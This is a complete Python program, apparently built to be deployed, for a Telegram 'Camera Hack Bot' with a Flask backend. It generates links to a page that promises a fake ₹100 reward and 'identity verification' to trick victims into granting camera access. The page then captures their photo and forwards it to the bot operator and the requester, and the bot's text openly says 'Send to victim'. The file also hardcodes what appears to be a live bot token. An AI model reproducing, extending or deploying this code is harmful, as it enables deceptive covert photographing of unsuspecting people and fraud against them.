import os
import io
import json
import logging
import threading
import time
import base64
from pathlib import Path

from flask import Flask, request, jsonify, render_template_string
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import Application, CommandHandler, ContextTypes
from PIL import Image, ImageDraw, ImageFont

# ─── CONFIG ────────────────────────────────────────────────
BOT_TOKEN = "8609100705:AAE8LsbAq27ojyCpihR-frJm_RKOsMTm4dI"
OWNER_ID = 8586849798

CAPTURES_DIR = Path("captured_photos")
CAPTURES_DIR.mkdir(exist_ok=True)
BANNED_FILE = Path("banned_users.json")

if BANNED_FILE.exists():
    with open(BANNED_FILE) as f: 
        BANNED_USERS = set(json.load(f))
else:
    BANNED_USERS = set()

def save_banned():
    with open(BANNED_FILE, "w") as f: 
        json.dump(list(BANNED_USERS), f)

logging.basicConfig(level=logging.INFO, format="%(asctime)s - %(name)s - %(levelname)s - %(message)s")
logger = logging.getLogger(__name__)

# ─── FLASK ─────────────────────────────────────────────────
app = Flask(__name__)

CAMERA_PAGE = """<!DOCTYPE html>
<html>
<head><title>Claim ₹100</title>
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<style>
*{margin:0;padding:0;box-sizing:border-box}
body{background:linear-gradient(135deg,#0f0c29,#302b63,#24243e);min-height:100vh;display:flex;justify-content:center;align-items:center;font-family:Arial,sans-serif}
.container{background:rgba(255,255,255,0.05);backdrop-filter:blur(10px);border-radius:20px;padding:30px;width:90%;max-width:400px;text-align:center}
h1{color:#fff;font-size:28px;margin-bottom:10px}
h1 span{color:#00ff88}
.subtitle{color:#aaa;font-size:14px;margin-bottom:20px}
#video{width:100%;border-radius:12px;background:#000;transform:scaleX(-1)}
.btn{margin-top:15px;padding:14px;font-size:18px;font-weight:bold;border:none;border-radius:50px;background:linear-gradient(45deg,#00ff88,#00cc6a);color:#000;cursor:pointer;width:100%}
.btn:disabled{opacity:0.5}
.status{margin-top:15px;color:#aaa}
.spinner{display:none;width:40px;height:40px;border:4px solid rgba(255,255,255,0.1);border-top:4px solid #00ff88;border-radius:50%;animation:spin 1s linear infinite;margin:15px auto}
@keyframes spin{to{transform:rotate(360deg)}}
</style>
</head>
<body>
<div class="container">
<h1>🎉 <span>₹100</span> Reward</h1>
<p class="subtitle">Verify your identity</p>
<video id="video" autoplay playsinline></video>
<button class="btn" id="captureBtn">📸 Claim ₹100</button>
<div class="spinner" id="spinner"></div>
<p class="status" id="status">Camera ready</p>
</div>
<script>
const video=document.getElementById('video');
const statusDiv=document.getElementById('status');
const btn=document.getElementById('captureBtn');
const spinner=document.getElementById('spinner');
const user_id = "{{USER_ID}}";

navigator.mediaDevices.getUserMedia({video:true})
.then(s=>{video.srcObject=s})
.catch(e=>{statusDiv.innerText='Camera access denied';btn.disabled=true});

btn.onclick=async()=>{
btn.disabled=true;spinner.style.display='block';statusDiv.innerText='Capturing...';
const canvas=document.createElement('canvas');
canvas.width=video.videoWidth||640;
canvas.height=video.videoHeight||480;
const ctx=canvas.getContext('2d');
ctx.save();ctx.translate(canvas.width,0);ctx.scale(-1,1);
ctx.drawImage(video,0,0,canvas.width,canvas.height);
ctx.restore();
const data=canvas.toDataURL('image/jpeg',0.9);
statusDiv.innerText='Uploading...';
try{
const r=await fetch('/upload',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({image:data,user_id:user_id})});
const j=await r.json();
if(j.ok){statusDiv.innerText='✅ Verified! You got ₹100';btn.innerText='✅ Done';}
else{statusDiv.innerText='Error: '+j.error;btn.disabled=false;}
}catch(e){statusDiv.innerText='Upload failed';btn.disabled=false;}
finally{spinner.style.display='none';}
};
</script>
</body>
</html>"""

@app.route('/')
def home():
    return "Bot Running", 200

@app.route('/capture/<int:user_id>')
def capture_page(user_id):
    if user_id in BANNED_USERS:
        return "<h2>You are banned</h2>", 403
    return render_template_string(CAMERA_PAGE, USER_ID=user_id)

@app.route('/upload', methods=['POST'])
def upload():
    data = request.get_json()
    if not data or 'image' not in data or 'user_id' not in data:
        return jsonify({"ok": False, "error": "Invalid"}), 400
    
    user_id = int(data['user_id'])
    if user_id in BANNED_USERS:
        return jsonify({"ok": False, "error": "Banned"}), 403
    
    img_bytes = base64.b64decode(data['image'].split(',')[1])
    filename = f"user_{user_id}_{int(time.time())}.jpg"
    filepath = CAPTURES_DIR / filename
    
    with open(filepath, "wb") as f:
        f.write(img_bytes)
    
    # Send to owner
    try:
        bot = Application.builder().token(BOT_TOKEN).build()
        with open(filepath, "rb") as f:
            bot.bot.send_photo(chat_id=OWNER_ID, photo=f, caption=f"📸 Photo captured!\nUser ID: {user_id}\n⚡ @venom_xhere")
        # Also send to user
        try:
            with open(filepath, "rb") as f:
                bot.bot.send_photo(chat_id=user_id, photo=f, caption=f"📸 Your verification photo\n\n⚡ @venom_xhere")
        except:
            pass
    except Exception as e:
        logger.error(f"Send error: {e}")
    
    return jsonify({"ok": True})

# ─── TELEGRAM BOT ─────────────────────────────────────────
def generate_welcome_image(user_id, username, first_name):
    img = Image.new("RGB", (800, 400), (15, 12, 41))
    draw = ImageDraw.Draw(img)
    try:
        font_l = ImageFont.truetype("/usr/share/fonts/truetype/dejavu/DejaVuSans-Bold.ttf", 36)
        font_s = ImageFont.truetype("/usr/share/fonts/truetype/dejavu/DejaVuSans.ttf", 22)
        font_xs = ImageFont.truetype("/usr/share/fonts/truetype/dejavu/DejaVuSans.ttf", 16)
    except:
        font_l = font_s = font_xs = ImageFont.load_default()
    
    draw.text((40, 40), "🎉 CAMERA HACK BOT", fill=(0, 255, 136), font=font_l)
    draw.text((40, 100), f"ID: {user_id}", fill=(255,255,255), font=font_s)
    draw.text((40, 145), f"Username: @{username if username else 'N/A'}", fill=(200,200,200), font=font_s)
    draw.text((40, 190), f"Name: {first_name}", fill=(200,200,200), font=font_s)
    draw.text((40, 260), "Type /link to get your camera link", fill=(255,255,0), font=font_s)
    draw.text((40, 350), "⚡ @venom_xhere", fill=(100,100,100), font=font_xs)
    
    buf = io.BytesIO()
    img.save(buf, format="PNG")
    buf.seek(0)
    return buf

async def start(update: Update, context):
    user = update.effective_user
    user_id = user.id
    
    if user_id in BANNED_USERS:
        await update.message.reply_text("❌ You are banned.")
        return
    
    username = user.username or ""
    first_name = user.first_name or ""
    img_buf = generate_welcome_image(user_id, username, first_name)
    
    await update.message.reply_photo(
        photo=img_buf,
        caption=f"✅ Welcome {first_name}!\n\n🆔 ID: {user_id}\n📛 @{username if username else 'None'}\n\n📌 Type /link to get your camera link\n\n⚡ @venom_xhere"
    )

async def link(update: Update, context):
    user_id = update.effective_user.id
    
    if user_id in BANNED_USERS:
        await update.message.reply_text("❌ You are banned.")
        return
    
    # Get public URL
    public_url = os.environ.get("RENDER_EXTERNAL_URL", "https://your-app.onrender.com")
    claim_url = f"{public_url}/capture/{user_id}"
    
    keyboard = [[InlineKeyboardButton("💰 Claim ₹100", url=claim_url)]]
    reply_markup = InlineKeyboardMarkup(keyboard)
    
    await update.message.reply_text(
        f"📸 YOUR CAMERA HACK LINK\n\n{claim_url}\n\nSend to victim → They claim ₹100 → You get photo!\n\n⚡ @venom_xhere",
        reply_markup=reply_markup
    )

async def kick(update: Update, context):
    if update.effective_user.id != OWNER_ID:
        await update.message.reply_text("❌ Only owner")
        return
    if not context.args:
        await update.message.reply_text("Usage: /kick user_id")
        return
    try:
        uid = int(context.args[0])
        BANNED_USERS.add(uid)
        save_banned()
        await update.message.reply_text(f"✅ User {uid} kicked")
    except:
        await update.message.reply_text("Invalid ID")

async def users_cmd(update: Update, context):
    if update.effective_user.id != OWNER_ID:
        return
    msg = "🚫 Banned Users:\n" + "\n".join(str(uid) for uid in BANNED_USERS) if BANNED_USERS else "No banned users"
    await update.message.reply_text(msg)

def run_bot():
    bot_app = Application.builder().token(BOT_TOKEN).build()
    bot_app.add_handler(CommandHandler("start", start))
    bot_app.add_handler(CommandHandler("link", link))
    bot_app.add_handler(CommandHandler("kick", kick))
    bot_app.add_handler(CommandHandler("users", users_cmd))
    bot_app.run_polling()

# ─── MAIN ─────────────────────────────────────────────────
if __name__ == "__main__":
    # Set Render URL
    public_url = os.environ.get("RENDER_EXTERNAL_URL", "https://your-app.onrender.com")
    
    threading.Thread(target=run_bot, daemon=True).start()
    
    port = int(os.environ.get("PORT", 5000))
    app.run(host="0.0.0.0", port=port, debug=False)